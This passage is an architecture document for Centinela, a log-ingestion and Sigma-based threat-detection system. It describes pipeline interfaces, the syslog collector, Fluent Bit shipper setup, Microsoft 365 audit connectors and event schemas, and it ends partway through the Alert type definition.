# Centinela — architecture

This document is the contract the build sessions share. If you change a contract (a type, an endpoint, a table), update this file in the same pull request and mention it in your summary.

## 1. Overview

Centinela ingests log lines, turns each line into a `NormalizedEvent`, stores events in PostgreSQL, evaluates every event against compiled Sigma rules, feeds rule matches into a correlation engine, and turns matches into deduplicated alerts. A React dashboard reads events, alerts, rules and statistics through a REST API and receives new alerts over Server-Sent Events.

Design goals, in order: correct detection semantics, safety with hostile input, explainable code, reasonable speed on a laptop (thousands of events per second), and a pleasant analyst experience in English and Spanish.

## 2. Components and data flow

### 2.1 Diagram

```mermaid
flowchart LR
  subgraph Sources
    A[Linux auth.log]
    B[nginx / Apache access logs]
    C[Windows event log JSON]
    J[systemd journal, Sysmon for Linux]
    E[Syslog: firewalls, servers]
    MS[Microsoft 365 unified audit log]
  end
  A --> FB[Fluent Bit on each host]
  B --> FB
  C --> FB
  J --> FB
  FB --> I
  A --> I
  B --> I
  C --> I
  J --> I
  E --> CO[Syslog collector, its own process: TLS, TCP, UDP, disk spool]
  CO --> I
  I[Ingest: POST /api/ingest or CLI] --> P[Parsers to NormalizedEvent]
  MS -->|polled over HTTPS| CN[Connectors: scheduler, sealed credentials, position]
  CN --> P
  P --> S[(events)]
  P --> D[Sigma matchers]
  R[rules/*.yml] --> D
  R --> K
  D --> K[Correlation engine]
  D --> AS[Alert sink: dedup and suppression]
  K --> AS
  ST[(hosts and streams)] --> M[Monitors: a host stopped sending]
  M --> AS
  AS --> AL[(alerts)]
  AS --> RT[SSE /api/stream]
  S --> API[REST API]
  AL --> API
  API --> W[React dashboard]
  RT --> W
```

### 2.2 Repository layout

```text
centinela/
  CLAUDE.md                    instructions for Claude sessions
  docs/                        ROADMAP, PLAN, ARCHITECTURE, DECISIONS, DETECTION, THREAT_MODEL, SECURITY
  data/mitre-attack/           compact ATT&CK tactics and techniques (from mitre/cti)
  rules/
    sigma/                     vendored SigmaHQ subset (DRL 1.1) + regression samples
    centinela/                 Centinela's own Sigma rules (base rules, building blocks)
    correlation/               Centinela's correlation rules (Sigma correlation format)
  content/sigma/               AI-generated playbooks and fixtures per rule (tools/content-pack)
  packages/
    shared/                    zod schemas + types shared by server, web and loggen
    server/
      migrations/              SQL migrations (node-pg-migrate), applied by `npm run db:migrate`
      src/
        config.ts  logger.ts  app.ts  index.ts
        pipeline/              interfaces and orchestrator (S0, finalized in S4)
        parsers/               linux_auth, nginx/apache access, windows/ (sysmon, windows_event; S1, S5, S13), syslog/, fortigate/ (S16), sysmon-linux/, journald (S15), m365/ (S17)
        ingest/                HTTP router and CLI (S1)
        detection/             loader, compiler, matcher, correlation, alerts (S2)
        db/                    migration runner, events-write (S1), queries and alert sink (S4)
        routes/                REST handlers (S0 stubs, S4 real)
        realtime/              SSE hub (S4)
        auth/  security/       (S6)
        content/               playbook loader (S7)
        shippers/              the Fluent Bit configuration of a host (S14)
        monitors/              checks on Centinela's own inputs, raising system alerts (S14)
        captures/              the capture sanitizer, npm run captures:sanitize (S14)
        connectors/            sources Centinela polls: scheduler, sealed credentials, m365/ (S17)
    web/
      src/
        app/  pages/  features/<area>/  components/ui/  api/  i18n/  mocks/
    loggen/                    seeded demo data generator with ground truth (S1, S5)
    collector/                 syslog collector: listeners, framing, disk spool, forwarder (S16)
  scripts/                     cloud-session-start.sh, demo helpers
    captures/                  sanitized captures of what shippers send, and how to record one (S14)
  tools/content-pack/          Python tool using the Claude Message Batches API
```

### 2.3 Pipeline interfaces

Defined in `packages/server/src/pipeline/types.ts` (S0). Implementations live in their owners' folders.

```ts
import type { NormalizedEvent, Alert, SourceType } from '@centinela/shared';

export interface IngestContext {
  source: SourceType;
  host: string;            // default host when the line does not carry one
  receivedAt: Date;
  timezone: string;        // IANA zone for timestamps without offset; default 'UTC'
  defaultYear?: number;    // for RFC 3164 timestamps; default receivedAt's year
  stream?: { kind: StreamKind; tokenId: string | null };  // who delivers (§8.1); default: the command line
  ack?: 'evaluated' | 'stored';                            // when the call ends (§6.2); default 'evaluated'
  acceptsHost?: (host: string) => boolean;                 // a scoped token's hosts (§9); events outside are rejected
  store?: EventStore;      // this call's own store instead of the pipeline's (S17, below); at most one batch
}

export type StreamKind = 'token' | 'upload' | 'cli' | 'collector' | 'connector';

export type ParseResult =
  | { ok: true; event: Omit<NormalizedEvent, 'id' | 'ingestedAt'> }
  | { ok: false; reason: string };

export interface Parser {
  readonly source: SourceType;
  readonly input: 'line' | 'object';   // a log line, or the JSON text of one event (§4, §9)
  parse(line: string, ctx: IngestContext): ParseResult;
}

export interface EventStore {
  /** Resolves with the events the database refuses for what they are, if any (below). */
  insertMany(
    events: NormalizedEvent[],
    meta?: { streamId: string | null },
  ): Promise<readonly RefusedEvent[] | void>;
}
export interface RefusedEvent { id: string; error: unknown }

/** Delivery streams (§8.1): provenance of every event, counters per stream. */
export interface StreamRegistry {
  resolve(key: { kind: StreamKind; tokenId: string | null; source: SourceType; host: string }): Promise<string>;
  record(id: string, counts: { accepted: number; rejected: number; late: number; lastEventTs: Date | null; at: Date }): Promise<void>;
}

/** Stored events read back for the detector after a restart (§6.3). */
export interface EventReader {
  byIds(ids: readonly string[]): Promise<NormalizedEvent[]>;
  after(position: string | null, limit: number): Promise<NormalizedEvent[]>;  // id order, without the command line's
  newestId(): Promise<string | null>;
}

/** The detector's saved state (§6.3). */
export interface CheckpointStore {
  load(): Promise<{ position: string | null; version: number; state: unknown } | null>;
  save(checkpoint: { position: string | null; version: number; state: unknown }): Promise<void>;
}

/** Snapshot of the rule, so the sink can build a full Alert without a rule lookup. */
export interface AlertRuleInfo {
  id: string;
  title: string;
  type: 'sigma' | 'correlation';
  level: Level;
  techniques: string[];
  tactics: string[];
  author: string | null;
  url: string | null;
  license: 'DRL-1.1' | 'MIT';
}

export interface AlertCandidate {
  rule: AlertRuleInfo;
  dedupKey: string;
  groupKey: string | null;
  eventIds: string[];        // contributing events, oldest first, at most 100
  firstSeen: string;         // ISO 8601
  lastSeen: string;
  host: string | null;
  entities: { ips: string[]; users: string[]; hosts: string[] };
}

export interface Detector {
  /** Evaluate one event at its detection time (§6.2); without it, at the event's own time. */
  process(event: NormalizedEvent, detectionTime?: number): AlertCandidate[];
  /** Advance event time without new events (end of a replay); returns pending matches. */
  flush(watermark: Date): AlertCandidate[];
  /** State to save across a restart, as plain JSON data (§6.3). */
  snapshot?(): unknown;
  restore?(snapshot: unknown): { restored: number; dropped: number };
}

export interface AlertSink {
  upsert(candidates: AlertCandidate[]): Promise<{ created: Alert[]; updated: Alert[] }>;
}

export interface AlertPublisher {
  publish(change: { type: 'alert.created' | 'alert.updated'; alert: Alert }): void;
}

export interface IngestSummary {
  accepted: number;
  rejected: number;
  rejections: Array<{ line: number; reason: string }>;  // first 20
  alertsCreated: number;
  alertsUpdated: number;
  durationMs: number;
  pending: number;   // accepted events not yet evaluated when the answer was written (ack=stored)
  late: number;      // accepted events that arrived behind events already evaluated (§6.2)
}

export interface Pipeline {
  ingest(lines: Iterable<string> | AsyncIterable<string>, ctx: IngestContext): Promise<IngestSummary>;
  drain(): Promise<void>;         // evaluate everything still waiting (the end of a bounded input)
  checkpoint(): Promise<boolean>; // save the detector's state; false when nothing changed
  restore(): Promise<RestoreSummary>;  // load it and evaluate what was stored after it; runs once
  stop(): void;                   // cancel the idle timer
  stats(): { buffered: number; evaluated: number; late: number; early: number; heldAlerts: number };
}
```

Orchestrator order per batch (up to 1,000 lines): parse each line → reject an event whose own host a scoped token may not send for (`host not allowed for this token`) → reject timestamps that are not dates, lie before year 1 or lie too far in the future → assign UUIDv7 ids and `ingestedAt` → `EventStore.insertMany` with the stream of the call → reject the lines of the events the database refuses (below) → hand the stored events to the reorder buffer → for what the buffer releases, in order: `Detector.process` → `AlertSink.upsert` → `AlertPublisher.publish` (§6.2). At the end of a call with `ack=evaluated`, everything up to the call's newest event is released; `Detector.flush` runs at the newest time evaluated. Ingest calls, the idle release, `drain`, `checkpoint` and `restore` share one queue and run one at a time.

An event the database can never store does not fail its batch (S16-R09). `EventStore.insertMany` writes a batch with one multi-row insert. When PostgreSQL refuses the data itself (SQLSTATE class 22, 23 or 54, the classes of the next paragraph), the store writes the batch again in one transaction: each group behind a savepoint, a refused group rolled back and stored as two halves, groups of eight or fewer one event at a time, until the events PostgreSQL refuses on their own are known. It returns those and commits the rest. The orchestrator rejects their lines with `refused by the database: <class> (SQLSTATE <code>)`, where the class is PostgreSQL's name for it (`data exception`, `integrity constraint violation`, `program limit exceeded`) and never its message, which can quote the value; `onEventWriteError` hears the error itself (the server logs it, with the index or constraint that refused). A refused event is counted once, in `IngestSummary.rejected` and in the stream's `rejected`, is not stored, and so never reaches the reorder buffer, the detector, a checkpoint or a restart. Any other failure (a lost connection, a deadlock, a full disk, an error Centinela does not know) rolls the transaction back and fails the call, as before: nothing of that batch is stored, and the shipper sends it again. The search costs about two inserts for each halving around a refused event: 23 for one among 1,000 and never more than 1,255 for a batch, which all 1,000 refused reach and one refused event in every eight nearly does, so the work grows with the refused events and not with their square (`test/db/events-write.test.ts`). The transaction's client is listened to while it is held: a connection lost during the search fails the call like any other failure, where an `error` event nobody listened for ended the server (`withTransaction`, S16-R12).

A call may bring its own `EventStore` (`IngestContext.store`, S17): the orchestrator then writes that call's events with it instead of its own. A connector uses it to write each chunk of records and the position that counts them in one transaction (§2.6), so a call with a store holds at most one batch of lines; the store throws if it is called twice. Everything after the insert (rejected lines, the reorder buffer, detection) is the same as for any call.

A failed `AlertSink.upsert` does not fail the call (S11, closing S12-R08). Its events are stored and the detector has counted them, so nothing would raise those alerts again: the orchestrator holds the candidates and writes them, in order and before any newer one, with the next write: the next batch, the end of the next call, the idle release, `drain` or `checkpoint`. Held candidates are tried again before every newer write, and on their own at most once per queued task. When PostgreSQL refuses the data itself (SQLSTATE class 22, data exception; 23, integrity constraint violation; or 54, program limit exceeded, such as a value too large for an index), the candidates are written one at a time and the ones it refuses are dropped and reported, so one bad alert cannot block every later one; any other failure (a dropped connection, a deadlock, a read-only standby during a failover, a lock timeout) holds them. At most 10,000 candidates are held; past that the oldest are dropped and reported. `onAlertWriteError` hears every failure (the server logs it). No checkpoint is saved while candidates are held: after a restart the last checkpoint is still before their events, which are evaluated again. `drain()` rejects with `AlertWriteError` while candidates are still held, so a command-line run fails instead of ending without its alerts. Publishing written alerts to the live view never throws into this: a publisher error is reported through `onBackgroundError`, so it cannot pass for a failed write and have the alerts written twice.

Wiring: `packages/server/src/pipeline/index.ts` (S0) exports `createPipeline(overrides?)`, which assembles the default implementation of each interface from its owner's module:

| Interface | Module (owner) | Until the owner implements it |
| --- | --- | --- |
| `Parser` registry | `src/parsers/index.ts` (S1) | empty registry: every line rejected with `unknown source` |
| `EventStore` | `src/db/events-write.ts` (S1) | stub that throws `not implemented (S1)` |
| `Detector` | `src/detection/index.ts` (S2) | no-op returning no candidates |
| `AlertSink` | in-memory sink in `src/pipeline/` (S0), PostgreSQL sink in `src/db/` (S4) | in-memory |
| `AlertPublisher` | `src/realtime/` (S4) | no-op |
| `StreamRegistry` | `src/db/streams.ts` (S12) | none without a database pool: events carry no stream |
| `CheckpointStore`, `EventReader` | `src/db/checkpoint.ts`, `src/db/events-recovery.ts` (S12) | none unless `createPipeline({ checkpoint: true })`: only the server saves its state |

The ingest router and CLI (S1) and every test call `createPipeline()`, so S1 and S2 only change the files they own; S4 changes the defaults in `pipeline/index.ts`. A session that needs a contract change (a field, a method) makes the smallest change in `pipeline/types.ts` or `packages/shared` and lists it in its summary.

### 2.4 Syslog collector (S16)

`packages/collector` runs as its own process, on the Centinela machine or closer to the senders. It is the only part of Centinela that listens to the network for logs: it receives syslog, keeps it on disk until the server has stored it, and sends it to `POST /api/ingest` like any shipper, with its own token (§9).

- Listeners (`listeners.ts`): TLS (RFC 5425), plain TCP and UDP (RFC 5426), each with the networks allowed to send to it. Plain TCP and UDP exist only when the configuration lists them, and a UDP listener cannot allow every address. A TLS listener with a client CA accepts only a certificate that CA signed and that is its sender's own (below). Frames are read by `framing.ts`: octet-counted or ended by LF (RFC 6587), both in one connection.
- Senders: an address is matched to the most specific `senders[].match`, which gives the source type (`syslog` or `fortigate`), the product of a `syslog` sender, the host recorded for messages that name none, the hosts its messages may name, the names of its certificate, and the time zone of timestamps without an offset. Each sender is one stream on the server (§8.1).
- Hosts (S16-R08): all senders share the collector's token, so its scope cannot keep them apart. Each sender has `hosts`, exact names or prefixes ending in `*`, at most 32; without the key, only its own `host`; any name must be written as `['*']`. The collector writes the list into every envelope and the server's parsers reject a message that names a host outside it (§4.5). A sender controls only the text of its message, which is one JSON string of the envelope: it cannot add or change a key.
- Certificates (`certificates.ts`, S16-R08): a sender's `certificate_names` say which client certificates are its own. A certificate carries a name when the name equals one of its subject alternative names of type DNS, without regard to ASCII case, or of type IP for an address, or its subject's common name when it has no DNS name there (RFC 6125); a wildcard in a certificate stands for nothing. The comparison is OpenSSL's (`X509Certificate.checkHost` and `checkIP`); the collector never parses a certificate's text. On a listener with a client CA a connection is kept only when its verified certificate carries one of its sender's names; a sender that states none is refused there, and `['*']` takes any certificate of the CA. A sender that states names is refused on every listener where it can show no certificate: plain TCP, UDP, TLS without a client CA.
- Checks, in order: the address is in the listener's networks, a sender matches it, the sender's certificate names allow this listener and, after the handshake, this certificate, the connection limits hold, each frame ends within its deadline, each message starts with a priority (`<0>` to `<191>`), the address is within its rate. What fails is dropped and counted, never forwarded; a refused certificate is also logged with its fingerprint, at most once a minute per sender.
- Envelope: each message becomes one NDJSON object, `{message, product?, transport, peer, received, hosts}` (§4.5).
- Spool (`spool.ts`): per sender, append-only segment files and a cursor. A batch is committed when the server answers `200` to `ack=stored`, so delivery is at least once: a crash between that answer and the commit sends the batch again. Past `spool.max_bytes` the oldest segment is deleted and its unsent messages are counted.
- Forwarder (`forwarder.ts`): one loop per sender, gzip NDJSON. `429` and `503` are waited out with `Retry-After`; network errors and other `5xx` are retried with a backoff from one to thirty seconds; `400`, `401`, `403`, `413` and `415` keep the batch and try again every minute, so fixing the configuration loses nothing. The status decides: a `200` commits the batch even when the connection breaks before its summary arrives (S16-R05). Messages the server rejects in a `200` (a host outside the sender's list or the token's, a line it cannot read, an event the database refuses) are counted in `rejectedByServer`, logged with the server's reasons and not sent again.
- Configuration: one YAML file validated with zod before anything listens (`collector.example.yml` explains every key, `collector.compose.yml` is the one `docker compose --profile collector` uses). The token comes from `COLLECTOR_TOKEN` or the file `server.token_file` names, never from the YAML.

The keys of one entry of `senders`:

| Key | Default | Meaning |
| --- | --- | --- |
| `name` | required | Lower-case letters, digits and `-`, at most 32; names the sender in logs and its folder in the spool |
| `match` | required | One address or a network; the most specific sender that contains an address takes it |
| `source` | required | `syslog` or `fortigate` |
| `product` | none | The Sigma product of a `syslog` sender (`linux`); not for `fortigate` |
| `host` | required | The request's host, and so the stream's; the host of a message that names none |
| `hosts` | `[host]` | The hosts its messages may name: exact names or prefixes ending in `*`, without regard to ASCII case, never a regex; at most 32 of at most 256 characters. `['*']` allows any name the token allows |
| `certificate_names` | none | The names its client certificate may carry, at most 16: DNS names, common names of letters, digits, `.`, `_` and `-`, or addresses without a zone. With it, the sender is accepted only on a listener with `client_ca_file`. `['*']` takes any certificate of that CA |
| `timezone` | `UTC` | IANA zone for timestamps without an offset |
| `messages_per_second` | `limits.messages_per_second` | The rate of each address of this sender |

### 2.5 Hosts and their shipper (S14)

A machine sends its logs with Fluent Bit, which Centinela configures but never installs: the analyst adds the host on the hosts page (`POST /api/hosts`, §9), chooses its system and sources, and gets a token scoped to that host's exact name and those sources (§8.2) with the configuration that uses it. The scope applies to the host each event names (§9), so the name added must be the one the machine writes in its logs: the short name syslog writes on Linux, and on Windows the computer name of its events, which in a domain is the full one (`pc-07.corp.example`). The add-host form says so and shows the command that prints it (`hostname -s`, or `hostname` when the journal is read, which carries the name the machine has; `(Get-WinEvent -LogName System -MaxEvents 1).MachineName`), and asks for the name after the system and what to collect, since the command depends on both (S14b-R03); a host added under another name shows refused lines and no events on the hosts page. `packages/server/src/shippers/fluent-bit.ts` makes the configuration with one pure function from checked options (system, sources, Windows channels, host name, server address, token), covered by a snapshot for each combination:

- Linux: one `tail` input per source with the raw line under `message` (the key the NDJSON decoder reads for `line` sources, §9): `/var/log/auth.log` and `/var/log/secure`, `/var/log/nginx/access.log`, `/var/log/apache2/access.log` and `/var/log/httpd/access_log`.
- Linux, the systemd journal (`journald`, S14b): one `systemd` input with a cursor file, `read_from_tail on` (without it the first start sends the whole journal the host keeps) and `lowercase` and `strip_underscores` off, so each entry arrives under journald's own field names, which the parser reads (§4.8). The journal holds what the auth log holds, and Sysmon for Linux's events where it is installed, so a host reads the auth log or the journal: `POST /api/hosts` and the generator refuse both together, because every sign-in would be stored twice and a rule that counts would reach its threshold with half the events. `sysmon_linux`, Sysmon's lines in `/var/log/syslog`, is not offered: any local user can write such a line and rsyslog cuts it at 8 KB (§12), and the journal carries the same events whole, up to the 64 KiB at which the library Fluent Bit reads the journal with may cut a field and Centinela cuts a message (§4.8). A `grep` filter on the journal's tag leaves out the entries Fluent Bit's own program wrote (`exclude` on `_EXE`, the program journald saw write an entry, under `/opt/fluent-bit/bin/fluent-bit`, where its packages install it): its `http` output logs every delivery and every failed try, as a service it logs to the journal, and sent like any other entry each delivery would make the next one, every flush, for ever (S14b-R01). No sender can set `_EXE`, so the rule hides nothing but what that program writes about itself; a Fluent Bit installed somewhere else needs its own path in the rule.
- Windows: one `winevtlog` input for the Security and Sysmon channels chosen, with `event_data_as_map` on (named event data, §4.4), `string_inserts` off and `read_existing_events` off.
- One `http` output per source, since a request carries one source: `json_lines` (NDJSON) without a date key (for the journal, with the record's time under `date` as ISO 8601: an entry's time is not one of its fields, §4.8), `compress gzip`, `uri /api/ingest?source=…&host=…&ack=stored`, the token in an `Authorization` header, `tls on` with `tls.verify on` and `tls.verify_hostname on` (off by default in Fluent Bit, which then accepts a certificate issued for any name), unlimited retries (Fluent Bit retries `429` and `503` and from 5.2 waits for `Retry-After`; other `4xx` answers drop the chunk), and a filesystem buffer under a state folder, capped at 500 MB per output.

The host name must match the ingest endpoint's rule (`^[A-Za-z0-9._-]{1,255}$`). The server address must be `https`, or plain `http` to `localhost`, `127.0.0.1` or `[::1]` (Fluent Bit on the same machine), because the file carries the token; it may not hold a user, password, query, fragment, whitespace, `\` or control characters, and its host and path are checked against allowlists of characters. Every value is then written as a double-quoted YAML scalar, so nothing an analyst types can start a key or a list item. The file's comments and the add-host screen show the same setup steps (`fluentBitCommands` in `packages/shared`): install from Fluent Bit's official page and verify the download as it says, create the state folder, make the file readable by administrators only, check it with `--dry-run`, run it.

What Centinela observes about hosts and how it notices one going quiet are in §8.3 and §7.1. Captures of what Fluent Bit really sends live in `scripts/captures/` (§13).

### 2.6 Connectors (S17)

A connector is a source Centinela reads by polling it itself, instead of waiting for a shipper: `packages/server/src/connectors/`, one kind so far, `m365` (Microsoft 365's unified audit log, `docs/decisions/S17.md`). It is marked experimental: it was built from Microsoft's documentation, without a tenant to record from.

- **Row** (`connectors`, §8.4): kind, name, settings, credentials sealed with `CONNECTOR_SECRET_KEY`, position, last run, last success, last error, failures in a row and next run. The name is the host of its events and of its delivery stream (kind `connector`, §8.1), lower-cased, and cannot change; nor can a Microsoft 365 connector's tenant, since the position belongs to that tenant's feed (S17-12).
- **Credentials** (`secrets.ts`): AES-256-GCM from Node's `crypto` under a key HKDF-SHA256 derives from `CONNECTOR_SECRET_KEY` (32 random bytes, base64), a random 96-bit nonce, a 128-bit tag, and the organization, connector id and kind as additional data, stored as `version || nonce || tag || ciphertext`. They are write-only: no answer, log line, error or audit row carries them. Without the key nothing runs and nothing can be added (§9), and the server says why when it starts: an error in production when connectors exist, a warning otherwise. A key that changed cannot open them: the connector shows `unavailable` and asks for its secret again.
- **Scheduler** (`index.ts`): on the wall clock, outside the deterministic detection engine, like the monitors (§7.1). Every 15 seconds it runs each enabled connector whose next run is due, one run per connector at a time. A run that succeeds is due again after the connector's interval (60 to 3,600 seconds, 300 by default); one that fails waits 1, 2, 4 ... up to 60 minutes, or what `Retry-After` asks on a `429` (1 second to 1 hour). A change through the API makes it due at once and forgets its backoff. A run reads its row again when it starts, once it holds the connector's place, and a scheduled run stops there if the row is no longer due: the row the scheduler listed can be older than the end of the last run (S17-R05). No wait is longer than an hour, so a next run more than two hours ahead was written by a clock that has been set back since, and is due now (S17-R02). A due row whose kind or settings do not validate is left out and reported once in the log, and the others run (S17-R13). The network work happens before anything reaches the pipeline, so a slow, throttled or failing source never holds back shippers or detection. Stopping the server aborts runs in progress and waits for them.
- **Writing** (`ingestChunk`): records go to the pipeline in chunks of at most 1,000, one ingest call each, with source `m365_audit`, the connector's name as host, `ack: 'stored'`, a `connector` stream, and a store of the call's own (§2.3) that inserts the events and writes the position in one transaction. A restart at any point resumes after the last chunk committed and never stores a record twice. Microsoft's feed can itself hold a record twice, by design, and leaves it to the reader to remove the second (S17-R15): before a chunk goes to the pipeline, the records whose `Id` the connector stored before (`connector_records`, §8.4) and the repeats inside the chunk are left out, so detection never sees them, and the ids of the rest are written in the chunk's transaction. Only a GUID, the type the schema gives `Id`, counts as one, without regard to case; a record with another id is stored as it comes. Repeats count as read in the position and are counted in the run's log line.
- **Errors** (`describeFailure`): a run's error is one of `auth_failed`, `forbidden`, `throttled`, `unavailable`, `invalid_response`, `subscription`, `credentials_unreadable`, `missing_key`, `storage` or `internal`, with a message in Centinela's words plus codes checked by pattern (HTTP status, `AF20022`, `AADSTS7000215`, `ECONNRESET`, a SQLSTATE), never the source's own text, which can quote what was sent. An error of unknown origin says to read the server's log, where it is logged whole. Status: `waiting` before the first run, `ok`, `failing`, `throttled`, `disabled`, or `unavailable` without the key or with credentials the key cannot open.

The Microsoft 365 connector (`m365/`) reads the Office 365 Management Activity API with an application the organization registers (permission `ActivityFeed.Read`, a client secret):

1. A token from `https://login.microsoftonline.com/{tenant}/oauth2/v2.0/token` (client credentials, `scope=https://manage.office.com/.default`), kept until five minutes before it expires, between runs too, for the same credentials.
2. `GET subscriptions/list`, and `POST subscriptions/start?contentType=` for each content type the settings name that is not enabled (`Audit.AzureActiveDirectory` and `Audit.Exchange` by default; `Audit.SharePoint` and `Audit.General` on request). Centinela never stops a subscription.
3. Per content type: finish the blob in progress, then `GET subscriptions/content?contentType=&startTime=&endTime=` in windows of at most 24 hours from the position's `listedTo` minus one hour (a new connector: the last 24 hours; never further back than Microsoft's seven days), following the `NextPageUri` header, or `NextPageUrl`, as Microsoft's troubleshooting page names it (S17-R09); then `GET` each blob not stored yet, oldest `contentCreated` first, each content id and each address once however often the listing names it (S17-R06). Content is listed by the time on Microsoft's clock, so a listing ends at that clock's time, read from the `Date` header of the feed's last answer, and never after this machine's: with a clock that runs ahead, a listing that ended at this machine's time claimed content that did not exist yet, and nothing was read (S17-R02). A wrong `Date` can only hold reading back; without one, this machine's clock is used. The same clock says what Microsoft still keeps, and a difference of five minutes or more is logged.
4. The entries of a blob that can be records (objects with `CreationTime` and `Id` as text; the others are counted in the run's log line) are sorted by `CreationTime`, `Id` and, for two that share both, their text, and stored in chunks with the position: per content type `listedTo`, `done` (the blobs of the last hour already stored, at most 20,000) and `current` (the blob being stored, how many of its records are and, for a blob whose answer could not be read, since when); `lost` counts what could never be read. A record nested too deep to be written as a line, or too long for one, is fitted first: long strings and arrays cut, nesting below eight levels dropped (S17-R04).

Every request carries `PublisherIdentifier`, the tenant's own id, has a 60-second deadline and a size limit on its answer (8 MiB, 64 MiB for a blob); a listing follows at most 500 pages. Every answer is checked with zod. A redirect is never followed (S17-R01): followed, a `307` or `308` answer to the token request would post the client secret to the address it names, and any redirect would take the request, and the answer, to a host nobody checked; such an answer is `invalid_response`. A URL Microsoft hands back gets the token only when it is `https://manage.office.com/api/v1.0/<this tenant>/activity/feed/...` (or `/api/v1/`), without port, user or fragment. `401` and `403` are `forbidden` (a `401` drops the cached token), `429` is `throttled` with its `Retry-After`, and so is `AF429` under any status, since Microsoft's troubleshooting page shows it with `403` (S17-R08); `AF20022` and `AF20023` are `subscription`, other `5xx` and network failures `unavailable`. A blob that is gone (`AF20050`, `AF20051`), larger than 64 MiB, or that holds more than four million values is passed and counted in `lost`, since it would fail the same way every time. The values (arrays, objects and their members) are counted in one pass over the text before it is parsed: the byte limit bounds the text, not the heap, and 64 MiB of empty objects ended the process (S17-R03). A blob answered with `200` and something that is not a list of records (not JSON, or not a list) may be a proxy's page in its place: it stays the blob in progress, the run fails as `invalid_response`, the next runs ask again, and it is passed and counted only after an hour of such answers (S17-R07). A connector stopped for more than seven days counts the gap as lost and logs it.

## 3. Data model (`packages/shared`)

All types are inferred from zod schemas so the server validates and the web client parses with the same definitions.

### 3.1 NormalizedEvent

```ts
export type SourceType = 'linux_auth' | 'nginx_access' | 'apache_access' | 'sysmon' | 'windows_event'
  | 'syslog' | 'fortigate'           // S16
  | 'sysmon_linux' | 'journald'      // S15
  | 'm365_audit';                    // S17
export type EventCategory = 'authentication' | 'iam' | 'session' | 'process' | 'web' | 'network' | 'file'
  | 'configuration' | 'registry' | 'driver' | 'library' | 'other';  // ECS values; the last four came with S13
export type Outcome = 'success' | 'failure' | 'unknown';
export interface LogSource { product?: string; service?: string; category?: string }
export type FieldValue = string | number | boolean | null;

export interface NormalizedEvent {
  id: string;                 // UUIDv7 assigned by the pipeline
  ts: string;                 // event time, ISO 8601 in UTC
  ingestedAt: string;         // ISO 8601 in UTC
  source: SourceType;
  host: string;
  logsources: LogSource[];    // Sigma logsources this event belongs to; primary first (§5.2)
  category: EventCategory;
  action: string;             // see §4 tables, e.g. 'ssh_login', 'http_request', 'process_start'
  outcome: Outcome;
  user?: string;              // at most 512 characters, so its index can hold it (S16-R01)
  srcIp?: string;             // IPv4 or IPv6, normalized (no brackets, no zone)
  srcPort?: number;
  message: string;            // raw line as received, truncated to 8,192 characters
  fields: Record<string, FieldValue>;
}
```

`fields` is the view that rules match against. It always contains ECS-style keys and, per source, the Sigma field names that SigmaHQ rules use:

| Key family | Examples | Present for |
| --- | --- | --- |
| ECS-style (always) | `event.action`, `event.outcome`, `event.category`, `host.name`, `process.name`, `process.pid`, `user.name`, `source.ip`, `source.port` | every source (when known) |
| Linux specifics | `ssh.method`, `ssh.invalid_user`, `sudo.command`, `sudo.target_user`, `sudo.tty`, `sudo.pwd`, `group.name`, `user.target.name`, `session.service` | `linux_auth`; `syslog` from a `linux` sender; `journald` |
| Sigma webserver | `c-ip`, `cs-username`, `cs-method`, `cs-uri-stem`, `cs-uri-query`, `cs-version`, `sc-status`, `sc-bytes`, `cs-referer`, `cs-user-agent` | `nginx_access`, `apache_access` |
| ECS web | `http.request.method`, `url.path`, `url.query`, `url.original`, `http.response.status_code`, `http.response.body.bytes`, `http.request.referrer`, `user_agent.original`, `http.version` | web sources |
| Sigma Windows | `Image`, `CommandLine`, `OriginalFileName`, `ParentImage`, `ParentCommandLine`, `User`, `IntegrityLevel`, `Hashes`, `TargetObject`, `TargetFilename`, `QueryName`, `ScriptBlockText`, ...; the Security log's own (`TargetUserName`, `LogonType`, `IpAddress`, `SubjectUserName`, `NewProcessName`, `ServiceName`, `TaskName`, ...); `EventID`, `Provider_Name`, `Channel`, `Computer` from the envelope | `sysmon`, `windows_event` |
| ECS Windows | `event.code`, `event.provider`, `winlog.channel` (the envelope), `user.domain`, `user.id`, `user.target.*`, `group.*`, `process.*`, `dll.*`, `registry.path`, `dns.question.name`, `file.*`, `destination.*` | `sysmon`, `windows_event` |
| ECS syslog | `log.syslog.priority`, `log.syslog.facility.code`, `log.syslog.facility.name`, `log.syslog.severity.code`, `log.syslog.severity.name`, `log.syslog.version`, `log.syslog.hostname`, `log.syslog.appname`, `log.syslog.procid`, `log.syslog.msgid`, `log.syslog.structured_data` | `syslog`, `fortigate` |
| Collector | `syslog.product`, `syslog.transport` (`udp`, `tcp`, `tls`, `mtls`), `syslog.peer` (the sender's address) | `syslog`, `fortigate` received by the collector |
| FortiGate | every pair under FortiOS's name (`type`, `subtype`, `logid`, `action`, `cfgpath`, `srcip`, `dstport`, `user`, `msg`, ...); `observer.*`, `destination.ip`, `destination.port`, `network.transport` | `fortigate` |
| Sigma Linux (Sysmon for Linux) | the event data under Sysmon's names (`Image`, `CommandLine`, `CurrentDirectory`, `User`, `LogonId`, `ParentImage`, `ParentCommandLine`, `ParentUser`, `DestinationIp`, `DestinationPort`, `Initiated`, `TargetFilename`, ...); `EventID`, `Provider_Name`, `Channel`, `Computer` from the envelope; `event.code`, `event.provider`, and the ECS keys of Sysmon on Windows (`process.*`, `process.parent.*`, `destination.*`, `network.*`, `file.*`) | `sysmon_linux`; `journald` entries of Sysmon |
| journald | `journald.cursor`, `journald.pid`, `journald.uid`, `journald.gid`, `journald.process.name`, `journald.process.executable`, `journald.process.command_line` (what journald knows about the program that logged), `systemd.unit`, `systemd.transport`, `log.syslog.facility.*`, `log.syslog.severity.*` | `journald` |
| Microsoft 365 | the record's scalar properties under their own names (`Operation`, `Workload`, `ResultStatus`, `UserId`, `ApplicationId`, ...), the pairs of `ExtendedProperties` and `Parameters` (`RequestType`, `ForwardTo`), `ModifiedProperties.<Name>.NewValue` and `.OldValue`; `event.provider`, `event.code`, `organization.id`, `user.target.name`, `m365.role`, `m365.forward_to`, `m365.forward_external` (§4.7) | `m365_audit` |

SigmaHQ rules use Sigma field names or keyword lists (matched against `message`). Centinela's own rules use the ECS-style keys.

### 3.2 Alert

```ts
export type Level = 'informational' | 'low' | 'medium' | 'high' | 'critical';
export type AlertStatus = 'new' | 'acknowledged' | 'closed';
export type Resolution = 'true_positive' | 'false_positive' | 'benign';

export interface Alert {
  id: string;                     // UUIDv7
  ruleId: string;
  ruleTitle: string;
